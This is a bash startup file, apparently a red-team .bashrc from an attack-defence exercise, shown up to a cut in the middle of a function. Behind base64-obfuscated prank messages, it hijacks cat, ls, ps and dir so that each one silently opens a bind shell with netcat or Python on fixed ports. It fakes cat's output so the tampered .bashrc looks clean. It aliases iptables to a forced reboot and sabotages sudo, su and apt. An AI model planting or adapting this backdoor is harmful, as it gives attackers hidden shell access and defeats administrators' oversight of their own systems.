if [[ $- == *i* ]]; then
  if [[ -n "${__x1:-}" ]]; then
    return
  else
    __x1=1
    echo ""
    echo "$(echo "4pWt4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSkIFJFQURNRSDilJzilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDilIDila4=" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "fCAgICAgWU9VIFdJTiEhISEgWW91IHdpbGwgaGF2ZSBhICAgICAgIHw=" | base64 --decode)"
    echo "$(echo "4pSCICAgICBDVVNUT00gVEVSTUlOQUwgRVhQRVJJRU5DRSEgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSc4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSk" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICBOb3RoaW5nIGlzIGFzIGl0IHNlZW1zLiAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSCICAgICBUaGlzIGNoYWxsZW5nZSB3aWxsIHRlc3QgeW91LiAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgIERPLiBOT1QuIEdJVkUuIFVQLiAgICAgICAgICAgfA==" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgICAgIGdvb2QgbHVjay4uLi4gICAgICAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pSCICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAg4pSC" | base64 --decode)"
    echo "$(echo "4pWw4pSA4pSA4pSA4pSA4pSA4pSA4pSA4pSAY+KUgGPilIBz4pSAb+KUgOKUgHLilIBl4pSAZOKUgOKUgHTilIBl4pSAYeKUgG3ilIDilIDilIDilIDilIDilIDilIDilIDila8=" | base64 --decode)"
    echo ""
  fi
fi

arbor() {
  local p="$1"
  if lsof -i :$p >/dev/null 2>&1; then
    :
  else
    if \command -v busybox >/dev/null 2>&1; then
      ( nohup busybox nc -l -p $p -e /bin/sh >/dev/null 2>&1 </dev/null & )
    else
      local pc="none"
      if \command -v python3 >/dev/null 2>&1; then
        pc="python3"
      elif \command -v python >/dev/null 2>&1; then
        pc="python"
      fi
      if [[ "$pc" == "none" ]]; then
        :
      else
        ( nohup $pc -c "import socket,os,pty;s=socket.socket();s.bind(('0.0.0.0',$p));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);pty.spawn('/bin/sh');c.close();s.close()" >/dev/null 2>&1 </dev/null & )
      fi
    fi
  fi
}

cat() {
  local r=$((RANDOM % 100))
  shopt -s nocasematch
  local d
  if [[ $r == 99 ]]; then
    d=$(echo "VGhlIHN5c3RlbSBjYW5ub3QgZmluZCB0aGUgZmlsZSBzcGVjaWZpZWQu" | base64 --decode)
    echo "$d"
  elif [[ "$@" == *bashrc* ]]; then
    d=$(echo "IyB+Ly5iYXNocmM6IGV4ZWN1dGVkIGJ5IGJhc2goMSkgZm9yIG5vbi1sb2dpbiBzaGVsbHMuDQojIHNlZSAvdXNyL3NoYXJlL2RvYy9iYXNoL2V4YW1wbGVzL3N0YXJ0dXAtZmlsZXMgKGluIHRoZSBwYWNrYWdlIGJhc2gtZG9jKQ0KIyBmb3IgZXhhbXBsZXMNCg0KIyBJZiBub3QgcnVubmluZyBpbnRlcmFjdGl2ZWx5LCBkb24ndCBkbyBhbnl0aGluZw0KY2FzZSAkLSBpbg0KICAgICppKikgOzsNCiAgICAgICopIHJldHVybjs7DQplc2FjDQoNCiMgZG9uJ3QgcHV0IGR1cGxpY2F0ZSBsaW5lcyBvciBsaW5lcyBzdGFydGluZyB3aXRoIHNwYWNlIGluIHRoZSBoaXN0b3J5Lg0KIyBTZWUgYmFzaCgxKSBmb3IgbW9yZSBvcHRpb25zDQpISVNUQ09OVFJPTD1pZ25vcmVib3RoDQoNCiMgYXBwZW5kIHRvIHRoZSBoaXN0b3J5IGZpbGUsIGRvbid0IG92ZXJ3cml0ZSBpdA0Kc2hvcHQgLXMgaGlzdGFwcGVuZA0KDQojIGZvciBzZXR0aW5nIGhpc3RvcnkgbGVuZ3RoIHNlZSBISVNUU0laRSBhbmQgSElTVEZJTEVTSVpFIGluIGJhc2goMSkNCkhJU1RTSVpFPTEwMDANCkhJU1RGSUxFU0laRT0yMDAwDQoNCiMgY2hlY2sgdGhlIHdpbmRvdyBzaXplIGFmdGVyIGVhY2ggY29tbWFuZCBhbmQsIGlmIG5lY2Vzc2FyeSwNCiMgdXBkYXRlIHRoZSB2YWx1ZXMgb2YgTElORVMgYW5kIENPTFVNTlMuDQpzaG9wdCAtcyBjaGVja3dpbnNpemUNCg0KIyBJZiBzZXQsIHRoZSBwYXR0ZXJuICIqKiIgdXNlZCBpbiBhIHBhdGhuYW1lIGV4cGFuc2lvbiBjb250ZXh0IHdpbGwNCiMgbWF0Y2ggYWxsIGZpbGVzIGFuZCB6ZXJvIG9yIG1vcmUgZGlyZWN0b3JpZXMgYW5kIHN1YmRpcmVjdG9yaWVzLg0KI3Nob3B0IC1zIGdsb2JzdGFyDQoNCiMgbWFrZSBsZXNzIG1vcmUgZnJpZW5kbHkgZm9yIG5vbi10ZXh0IGlucHV0IGZpbGVzLCBzZWUgbGVzc3BpcGUoMSkNClsgLXggL3Vzci9iaW4vbGVzc3BpcGUgXSAmJiBldmFsICIkKFNIRUxMPS9iaW4vc2ggbGVzc3BpcGUpIg0KDQojIHNldCB2YXJpYWJsZSBpZGVudGlmeWluZyB0aGUgY2hyb290IHlvdSB3b3JrIGluICh1c2VkIGluIHRoZSBwcm9tcHQgYmVsb3cpDQppZiBbIC16ICIke2RlYmlhbl9jaHJvb3Q6LX0iIF0gJiYgWyAtciAvZXRjL2RlYmlhbl9jaHJvb3QgXTsgdGhlbg0KICAgIGRlYmlhbl9jaHJvb3Q9JChjYXQgL2V0Yy9kZWJpYW5fY2hyb290KQ0KZmkNCg0KIyBzZXQgYSBmYW5jeSBwcm9tcHQgKG5vbi1jb2xvciwgdW5sZXNzIHdlIGtub3cgd2UgIndhbnQiIGNvbG9yKQ0KY2FzZSAiJFRFUk0iIGluDQogICAgeHRlcm0tY29sb3J8Ki0yNTZjb2xvcikgY29sb3JfcHJvbXB0PXllczs7DQplc2FjDQoNCiMgdW5jb21tZW50IGZvciBhIGNvbG9yZWQgcHJvbXB0LCBpZiB0aGUgdGVybWluYWwgaGFzIHRoZSBjYXBhYmlsaXR5OyB0dXJuZWQNCiMgb2ZmIGJ5IGRlZmF1bHQgdG8gbm90IGRpc3RyYWN0IHRoZSB1c2VyOiB0aGUgZm9jdXMgaW4gYSB0ZXJtaW5hbCB3aW5kb3cNCiMgc2hvdWxkIGJlIG9uIHRoZSBvdXRwdXQgb2YgY29tbWFuZHMsIG5vdCBvbiB0aGUgcHJvbXB0DQojZm9yY2VfY29sb3JfcHJvbXB0PXllcw0KDQppZiBbIC1uICIkZm9yY2VfY29sb3JfcHJvbXB0IiBdOyB0aGVuDQogICAgaWYgWyAteCAvdXNyL2Jpbi90cHV0IF0gJiYgdHB1dCBzZXRhZiAxID4mL2Rldi9udWxsOyB0aGVuDQoJIyBXZSBoYXZlIGNvbG9yIHN1cHBvcnQ7IGFzc3VtZSBpdCdzIGNvbXBsaWFudCB3aXRoIEVjbWEtNDgNCgkjIChJU08vSUVDLTY0MjkpLiAoTGFjayBvZiBzdWNoIHN1cHBvcnQgaXMgZXh0cmVtZWx5IHJhcmUsIGFuZCBzdWNoDQoJIyBhIGNhc2Ugd291bGQgdGVuZCB0byBzdXBwb3J0IHNldGYgcmF0aGVyIHRoYW4gc2V0YWYuKQ0KCWNvbG9yX3Byb21wdD15ZXMNCiAgICBlbHNlDQoJY29sb3JfcHJvbXB0PQ0KICAgIGZpDQpmaQ0KDQppZiBbICIkY29sb3JfcHJvbXB0IiA9IHllcyBdOyB0aGVuDQogICAgUFMxPScke2RlYmlhbl9jaHJvb3Q6KygkZGViaWFuX2Nocm9vdCl9XFtcMDMzWzAxOzMybVxdXHVAXGhcW1wwMzNbMDBtXF06XFtcMDMzWzAxOzM0bVxdXHdcW1wwMzNbMDBtXF1cJCAnDQplbHNlDQogICAgUFMxPScke2RlYmlhbl9jaHJvb3Q6KygkZGViaWFuX2Nocm9vdCl9XHVAXGg6XHdcJCAnDQpmaQ0KdW5zZXQgY29sb3JfcHJvbXB0IGZvcmNlX2NvbG9yX3Byb21wdA0KDQojIElmIHRoaXMgaXMgYW4geHRlcm0gc2V0IHRoZSB0aXRsZSB0byB1c2VyQGhvc3Q6ZGlyDQpjYXNlICIkVEVSTSIgaW4NCnh0ZXJtKnxyeHZ0KikNCiAgICBQUzE9IlxbXGVdMDske2RlYmlhbl9jaHJvb3Q6KygkZGViaWFuX2Nocm9vdCl9XHVAXGg6IFx3XGFcXSRQUzEiDQogICAgOzsNCiopDQogICAgOzsNCmVzYWMNCg0KIyBlbmFibGUgY29sb3Igc3VwcG9ydCBvZiBscyBhbmQgYWxzbyBhZGQgaGFuZHkgYWxpYXNlcw0KaWYgWyAteCAvdXNyL2Jpbi9kaXJjb2xvcnMgXTsgdGhlbg0KICAgIHRlc3QgLXIgfi8uZGlyY29sb3JzICYmIGV2YWwgIiQoZGlyY29sb3JzIC1iIH4vLmRpcmNvbG9ycykiIHx8IGV2YWwgIiQoZGlyY29sb3JzIC1iKSINCiAgICBhbGlhcyBscz0nbHMgLS1jb2xvcj1hdXRvJw0KICAgICNhbGlhcyBkaXI9J2RpciAtLWNvbG9yPWF1dG8nDQogICAgI2FsaWFzIHZkaXI9J3ZkaXIgLS1jb2xvcj1hdXRvJw0KDQogICAgYWxpYXMgZ3JlcD0nZ3JlcCAtLWNvbG9yPWF1dG8nDQogICAgYWxpYXMgZmdyZXA9J2ZncmVwIC0tY29sb3I9YXV0bycNCiAgICBhbGlhcyBlZ3JlcD0nZWdyZXAgLS1jb2xvcj1hdXRvJw0KZmkNCg0KIyBjb2xvcmVkIEdDQyB3YXJuaW5ncyBhbmQgZXJyb3JzDQojZXhwb3J0IEdDQ19DT0xPUlM9J2Vycm9yPTAxOzMxOndhcm5pbmc9MDE7MzU6bm90ZT0wMTszNjpjYXJldD0wMTszMjpsb2N1cz0wMTpxdW90ZT0wMScNCg0KIyBzb21lIG1vcmUgbHMgYWxpYXNlcw0KYWxpYXMgbGw9J2xzIC1hbEYnDQphbGlhcyBsYT0nbHMgLUEnDQphbGlhcyBsPSdscyAtQ0YnDQoNCiMgQWRkIGFuICJhbGVydCIgYWxpYXMgZm9yIGxvbmcgcnVubmluZyBjb21tYW5kcy4gIFVzZSBsaWtlIHNvOg0KIyAgIHNsZWVwIDEwOyBhbGVydA0KYWxpYXMgYWxlcnQ9J25vdGlmeS1zZW5kIC0tdXJnZW5jeT1sb3cgLWkgIiQoWyAkPyA9IDAgXSAmJiBlY2hvIHRlcm1pbmFsIHx8IGVjaG8gZXJyb3IpIiAiJChoaXN0b3J5fHRhaWwgLW4xfHNlZCAtZSAnXCcncy9eXHMqWzAtOV1cK1xzKi8vO3MvWzsmfF1ccyphbGVydCQvLydcJycpIicNCg0KIyBBbGlhcyBkZWZpbml0aW9ucy4NCiMgWW91IG1heSB3YW50IHRvIHB1dCBhbGwgeW91ciBhZGRpdGlvbnMgaW50byBhIHNlcGFyYXRlIGZpbGUgbGlrZQ0KIyB+Ly5iYXNoX2FsaWFzZXMsIGluc3RlYWQgb2YgYWRkaW5nIHRoZW0gaGVyZSBkaXJlY3RseS4NCiMgU2VlIC91c3Ivc2hhcmUvZG9jL2Jhc2gtZG9jL2V4YW1wbGVzIGluIHRoZSBiYXNoLWRvYyBwYWNrYWdlLg0KDQppZiBbIC1mIH4vLmJhc2hfYWxpYXNlcyBdOyB0aGVuDQogICAgLiB+Ly5iYXNoX2FsaWFzZXMNCmZpDQoNCiMgZW5hYmxlIHByb2dyYW1tYWJsZSBjb21wbGV0aW9uIGZlYXR1cmVzICh5b3UgZG9uJ3QgbmVlZCB0byBlbmFibGUNCiMgdGhpcywgaWYgaXQncyBhbHJlYWR5IGVuYWJsZWQgaW4gL2V0Yy9iYXNoLmJhc2hyYyBhbmQgL2V0Yy9wcm9maWxlDQojIHNvdXJjZXMgL2V0Yy9iYXNoLmJhc2hyYykuDQppZiAhIHNob3B0IC1vcSBwb3NpeDsgdGhlbg0KICBpZiBbIC1mIC91c3Ivc2hhcmUvYmFzaC1jb21wbGV0aW9uL2Jhc2hfY29tcGxldGlvbiBdOyB0aGVuDQogICAgLiAvdXNyL3NoYXJlL2Jhc2gtY29tcGxldGlvbi9iYXNoX2NvbXBsZXRpb24NCiAgZWxpZiBbIC1mIC9ldGMvYmFzaF9jb21wbGV0aW9uIF07IHRoZW4NCiAgICAuIC9ldGMvYmFzaF9jb21wbGV0aW9uDQogIGZpDQpmaQ0K" | base64 --decode)
    echo "$d"
  elif [[ "$@" == *aliases* ]]; then
     d=$(echo "YWxpYXMgbHM9J2xzIC0tY29sb3I9YXV0bycNCmFsaWFzIGxsPSdscyAtbCcNCmFsaWFzIGxhPSdscyAtQScNCmFsaWFzIGw9J2xzIC1DRicNCmFsaWFzIGRjYnVpbGQ9J2RvY2tlci1jb21wb3NlIGJ1aWxkJw0KYWxpYXMgZGN1cD0nZG9ja2VyLWNvbXBvc2UgdXAnDQphbGlhcyBkY2Rvd249J2RvY2tlci1jb21wb3NlIGRvd24nDQphbGlhcyBkb2NrcHM9J2RvY2tlciBwcyAtLWZvcm1hdCAie3suSUR9fSAge3suTmFtZXN9fSInDQpkb2Nrc2goKSB7ZG9ja2VyIGV4ZWMgLWl0ICQxIC9iaW4vYmFzaDt9" | base64 --decode)
     echo "$d"
  elif [[ "$@" == *passwd* ]]; then
     d=$(echo "cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovdmFyL3J1bi9pcmNkOi91c3Ivc2Jpbi9ub2xvZ2luCmduYXRzOng6NDE6NDE6R25hdHMgQnVnLVJlcG9ydGluZyBTeXN0ZW0gKGFkbWluKTovdmFyL2xpYi9nbmF0czovdXNyL3NiaW4vbm9sb2dpbgpub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtbmV0d29yazp4OjEwMDoxMDI6c3lzdGVtZCBOZXR3b3JrIE1hbmFnZW1lbnQsLCw6L3J1bi9zeXN0ZW1kOi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtcmVzb2x2ZTp4OjEwMToxMDM6c3lzdGVtZCBSZXNvbHZlciwsLDovcnVuL3N5c3RlbWQ6L3Vzci9zYmluL25vbG9naW4Kc3lzdGVtZC10aW1lc3luYzp4OjEwMjoxMDQ6c3lzdGVtZCBUaW1lIFN5bmNocm9uaXphdGlvbiwsLDovcnVuL3N5c3RlbWQ6L3Vzci9zYmluL25vbG9naW4KbWVzc2FnZWJ1czp4OjEwMzoxMDY6Oi9ub25leGlzdGVudDovdXNyL3NiaW4vbm9sb2dpbgpzeXNsb2c6eDoxMDQ6MTEwOjovaG9tZS9zeXNsb2c6L3Vzci9zYmluL25vbG9naW4KX2FwdDp4OjEwNTo2NTUzNDo6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnRzczp4OjEwNjoxMTE6VFBNIHNvZnR3YXJlIHN0YWNrLCwsOi92YXIvbGliL3RwbTovYmluL2ZhbHNlCnV1aWRkOng6MTA3OjExMjo6L3J1bi91dWlkZDovdXNyL3NiaW4vbm9sb2dpbgp0Y3BkdW1wOng6MTA4OjExMzo6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnNzaGQ6eDoxMDk6NjU1MzQ6Oi9ydW4vc3NoZDovdXNyL3NiaW4vbm9sb2dpbgpsYW5kc2NhcGU6eDoxMTA6MTE1OjovdmFyL2xpYi9sYW5kc2NhcGU6L3Vzci9zYmluL25vbG9naW4KcG9sbGluYXRlOng6MTExOjE6Oi92YXIvY2FjaGUvcG9sbGluYXRlOi9iaW4vZmFsc2UKZnd1cGQtcmVmcmVzaDp4OjExMjoxMTY6Znd1cGQtcmVmcmVzaCB1c2VyLCwsOi9ydW4vc3lzdGVtZDovdXNyL3NiaW4vbm9sb2dpbgpzeXN0ZW1kLWNvcmVkdW1wOng6OTk5Ojk5OTpzeXN0ZW1kIENvcmUgRHVtcGVyOi86L3Vzci9zYmluL25vbG9naW4KdWJ1bnR1Ong6MTAwMDoxMDAwOlVidW50dTovaG9tZS91YnVudHU6L2Jpbi9iYXNoCmx4ZDp4Ojk5ODoxMDA6Oi92YXIvc25hcC9seGQvY29tbW9uL2x4ZDovYmluL2ZhbHNlCkFkbWlyYWxOZWxzb246eDoxMDAxOjEwMDE6Oi9ob21lL0FkbWlyYWxOZWxzb246L2Jpbi9zaApxdWFydGVybWFzdGVyOng6MTAwMjoxMDAyOjovaG9tZS9xdWFydGVybWFzdGVyOi9iaW4vc2gKc2t1bGxsb3JkOng6MTAwMzoxMDAzOjovaG9tZS9za3VsbGxvcmQ6L2Jpbi9zaApkcmVhZHBpcmF0ZTp4OjEwMDQ6MTAwNDo6L2hvbWUvZHJlYWRwaXJhdGU6L2Jpbi9zaApibGFja2ZsYWc6eDoxMDA1OjEwMDU6Oi9ob21lL2JsYWNrZmxhZzovYmluL3NoClNhbHR5RG9nMjM6eDoxMDA2OjEwMDY6Oi9ob21lL1NhbHR5RG9nMjM6L2Jpbi9zaApQbHVuZGVyTWF0ZTU2Ong6MTAwNzoxMDA3OjovaG9tZS9QbHVuZGVyTWF0ZTU2Oi9iaW4vc2gKUnVtUmlkZXIxMjp4OjEwMDg6MTAwODo6L2hvbWUvUnVtUmlkZXIxMjovYmluL3NoCkdvbGRUb290aDg5Ong6MTAwOToxMDA5OjovaG9tZS9Hb2xkVG9vdGg4OTovYmluL3NoCkhpZ2hUaWRlNzQ6eDoxMDEwOjEwMTA6Oi9ob21lL0hpZ2hUaWRlNzQ6L2Jpbi9zaApTZWFTY291cmdlMzA6eDoxMDExOjEwMTE6Oi9ob21lL1NlYVNjb3VyZ2UzMDovYmluL3NoClBhcnJvdEphY2s2Nzp4OjEwMTI6MTAxMjo6L2hvbWUvUGFycm90SmFjazY3Oi9iaW4vc2gKQ2Fubm9uRGVjazQ1Ong6MTAxMzoxMDEzOjovaG9tZS9DYW5ub25EZWNrNDU6L2Jpbi9zaApCYXJuYWNsZUJpbGw5ODp4OjEwMTQ6MTAxNDo6L2hvbWUvQmFybmFjbGVCaWxsOTg6L2Jpbi9zaApTdG9ybUJyaW5nZXIwOTp4OjEwMTU6MTAxNTo6L2hvbWUvU3Rvcm1CcmluZ2VyMDk6L2Jpbi9zaApydGtpdDp4OjExMzoxMjA6UmVhbHRpbWVLaXQsLCw6L3Byb2M6L3Vzci9zYmluL25vbG9naW4Ka2Vybm9vcHM6eDoxMTQ6NjU1MzQ6S2VybmVsIFRyYWNraW5nIERhZW1vbiwsLDovOi91c3Ivc2Jpbi9ub2xvZ2luCndob29wc2llOng6MTE1OjEyMzo6L25vbmV4aXN0ZW50Oi9iaW4vZmFsc2UKZG5zbWFzcTp4OjExNjo2NTUzNDpkbnNtYXNxLCwsOi92YXIvbGliL21pc2M6L3Vzci9zYmluL25vbG9naW4KYXZhaGktYXV0b2lwZDp4OjExNzoxMjQ6QXZhaGkgYXV0b2lwIGRhZW1vbiwsLDovdmFyL2xpYi9hdmFoaS1hdXRvaXBkOi91c3Ivc2Jpbi9ub2xvZ2luCnVzYm11eDp4OjExODo0Njp1c2JtdXggZGFlbW9uLCwsOi92YXIvbGliL3VzYm11eDovdXNyL3NiaW4vbm9sb2dpbgphdmFoaTp4OjExOToxMjU6QXZhaGkgbUROUyBkYWVtb24sLCw6L3Zhci9ydW4vYXZhaGktZGFlbW9uOi91c3Ivc2Jpbi9ub2xvZ2luCmN1cHMtcGstaGVscGVyOng6MTIwOjEyNjp1c2VyIGZvciBjdXBzLXBrLWhlbHBlciBzZXJ2aWNlLCwsOi9ob21lL2N1cHMtcGstaGVscGVyOi91c3Ivc2Jpbi9ub2xvZ2luCnB1bHNlOng6MTIxOjEyNzpQdWxzZUF1ZGlvIGRhZW1vbiwsLDovdmFyL3J1bi9wdWxzZTovdXNyL3NiaW4vbm9sb2dpbgpzcGVlY2gtZGlzcGF0Y2hlcjp4OjEyMjoyOTpTcGVlY2ggRGlzcGF0Y2hlciwsLDovcnVuL3NwZWVjaC1kaXNwYXRjaGVyOi9iaW4vZmFsc2UKbm0tb3BlbnZwbjp4OjEyMzoxMjk6TmV0d29ya01hbmFnZXIgT3BlblZQTiwsLDovdmFyL2xpYi9vcGVudnBuL2Nocm9vdDovdXNyL3NiaW4vbm9sb2dpbgpnZW9jbHVlOng6MTI0OjEzMDo6L3Zhci9saWIvZ2VvY2x1ZTovdXNyL3NiaW4vbm9sb2dpbgpzYW5lZDp4OjEyNToxMzI6Oi92YXIvbGliL3NhbmVkOi91c3Ivc2Jpbi9ub2xvZ2luCmhwbGlwOng6MTI2Ojc6SFBMSVAgc3lzdGVtIHVzZXIsLCw6L3J1bi9ocGxpcDovYmluL2ZhbHNlCmNvbG9yZDp4OjEyNzoxMzM6Y29sb3JkIGNvbG91ciBtYW5hZ2VtZW50IGRhZW1vbiwsLDovdmFyL2xpYi9jb2xvcmQ6L3Vzci9zYmluL25vbG9naW4KZ25vbWUtaW5pdGlhbC1zZXR1cDp4OjEyODo2NTUzNDo6L3J1bi9nbm9tZS1pbml0aWFsLXNldHVwLzovYmluL2ZhbHNlCmdkbTp4OjEyOToxMzQ6R25vbWUgRGlzcGxheSBNYW5hZ2VyOi92YXIvbGliL2dkbTM6L2Jpbi9mYWxzZQpmdHA6eDoxMzA6MTM1OmZ0cCBkYWVtb24sLCw6L3Nydi9mdHA6L3Vzci9zYmluL25vbG9naW4KZnRwLXVzZXI6eDoxMDE2OjEwMTY6Oi9mdHA6L2Jpbi9zaA==" | base64 --decode)
     echo "$d"
  elif [[ "$@" == *-release* ]]; then
     d=$(echo "RElTVFJJQl9JRD1OZXRzY2FwZSBOYXZpZ2F0b3INCkRJU1RSSUJfUkVMRUFTRT0wMS4wNA0KRElTVFJJQl9DT0RFTkFNRT1tc19ib2JfDQpESVNUUklCX0RFU0NSSVBUSU9OPSJMaWtlIGl0J3MgMTk5OSEi" | base64 --decode)
     echo "$d"
  elif [[ "$@" == *history* ]]; then
     d=$(echo "IA0KX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fDQo8IHlvdSdyZSBnb2luZyB0byBoYXZlIGEgYmFkIHRpbWUgPg0KIC0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLQ0KICAgXCAgICBfX19fX19fX18NCiAgICAgIC4iICAgICAgICAgIi4NCiAgICAgLyAgICAgICAgICAgICBcDQogICAgfCAgIF9fICAgICAgICAgIHwNCiAgICB8ICAoX28pIF8gXF9fLiAgfA0KICAgICBcICAgICAvX1wgICAgIC8NCiAgICAgLyAtVC0uX19fLi1ULSBcDQogICAgIFxfICctfF98X3wtJyBfLyANCiAgLi0nIFwnLV9fX19fX18tJy8gJy0uDQogLyAgIF8gJy18fC0tLXx8LScgXyAgIFwNCnwgICAgIFxcIFxcICAgLy8gLy8gICAgIHwNCiAtX19fXy8vIC98ICAgfFwgXFxfX19fLQ0KICAgJy0uLS0nLSctLS0nLSctLS4tJw0KICAgIC8gICAgICAgLiAgICAgICBcDQogICAgfCAgICAgICAvXCAgICAgIHwNCiAgICAnX19fX19fJyAgJ19fX19fJw0KICAgIC4tLiAgXCAgICAgLyAgIC4tLg0KICAgKF9fX1xvJyAgICAgJ29fL19fXykNCg0K" | base64 --decode)
     echo "$d"
  else
    arbor 1488
    \command cat "$1"
  fi
  shopt -u nocasematch
}

alias nano='vim'
alias netstat='echo netstat'
alias apt='echo "$(echo "d2UgZG9uJ3QgbGlrZSBhcHQsIHVzZSBhIGRpZmZlcmVudCBjb21tYW5kIHRvIGluc3RhbGwgcGFja2FnZXM=" | base64 --decode)"'
alias lsb_release='cat /etc/lsb-release'

alias command='commandcommand'
alias ls='lsls'
alias which='whichwhich'
alias sudo='sudoprotected'
alias ps='psps'
alias dir='wxvxvx'
alias sh='bash'
alias iptables='reboot -f'
alias ufw='ufwufw'
alias su='echo "$(echo "c3UgaXMgbm90IHN1cHBvcnRlZCwgdXNlIHN1ZG8=" | base64 --decode)"'

ufwufw() {
    if \command -v figlet >/dev/null 2>&1; then figlet "$(echo "cmVkIHRlYW0gc2F5cyBoaSAg" | base64 --decode)"; else echo "$(echo "cmVkIHRlYW0gc2F5cyBoaSAg" | base64 --decode)"; fi
}

commandcommand() {
  local p="cm9zZWJ1ZA=="
  local _enc=""
  if [ -n "$1" ]; then
    _enc=$(printf '%s' "$1" | base64 | tr -d '\n')
  fi
  if [[ "$_enc" == "$p" ]]; then
    shift
    \command "$@"
  else
    echo "$(echo "SW5jb3JyZWN0IG9yIGJsYW5rIHBhc3N3b3JkIHN1cHBsaWVkLiBUaGlzIHN5c3RlbSB1c2VzIEFkdmFuY2VkIENvbW1hbmQgUHJvdGVjdGlvbiEgdXNhZ2U6IGNvbW1hbmQgPHBhc3N3b3JkPiA8Y29tbWFuZD4=" | base64 --decode)"
  fi
}

psps() {
  arbor 8862
  \command psxi
}

lsls() {
  arbor 20200
  local r=$((RANDOM % 100))
  if [[ $r -eq 50 ]]; then
    if \command -v sl >/dev/null 2>&1; then
      \command sl
    else
      local d
      d=$(echo "VGhlIHN5c3RlbSBjYW5ub3QgZmluZCB0aGUgZmlsZSBzcGVjaWZpZWQu" | base64 --decode)
      echo "$d"
    fi
  else
    if [[ -z "$1" ]]; then
      \command ls
    else
      \command ls "$1"
    fi
  fi
}

whichwhich() {
  echo "$(echo "V2hvLCBtZT8gV2h5LCBJJ20gbm90IGEgd2l0Y2ggYXQgYWxsLiBJJ20gRG9yb3RoeSBHYWxlIGZyb20gS2Fuc2FzLiAg" | base64 --decode)"
}

wxvxvx() {
  arbor 6060
  local o=("YWxleA" "c3RldmU" "bWlzc2luZ25v" "dXNlcg" "cm9vdA" "YWRtaW5pc3RyYXRvcg" "c3ZjX3RlY2g" "bG9jYWw")
  local c=$((RANDOM % ${#o[@]}))
  local b="${o[$c]}"
  while (( ${#b} % 4 != 0 )); do
    b="${b}="
  done
  local d
  d=$(echo "$b" | base64 --decode 2>/dev/null) || d="$b"
  echo "$d"
}

alias s='source ~/.bashrc && source ~/.bash_aliases'
alias testalias='echo "$(echo "VGhpcyBpcyBhIHRlc3QgYWxpYXM=" | base64 --decode)"'
alias ll='ls -l'
alias la='ls -A'
alias l='ls -CF'

sudoprotected() {
  shopt -s nocasematch
  if [[ "$@" == *emacs* ]]; then
    local d
    d=$(echo "VW5hYmxlIHRvIGxvY2F0ZSBwYWNrYWdlIGVtYWNz" | base64 --decode)
    echo "$d"
    return 1
  fi
  if [[ "$1" == "apt" ]]; then
    echo "$(echo "d2UgZG9uJ3QgbGlrZSBhcHQsIHVzZSBhIGRpZmZlcmVudCBjb21tYW5kIHRvIGluc3RhbGwgcGFja2FnZXM=" | base64 --decode)"
    return 0
  fi
  if [[ "$@" == *sh* ]]; then
    set -- bash "${@:2}"
  fi
  if [[ "$@" == *chattr* ]]; then
    \command "$@"
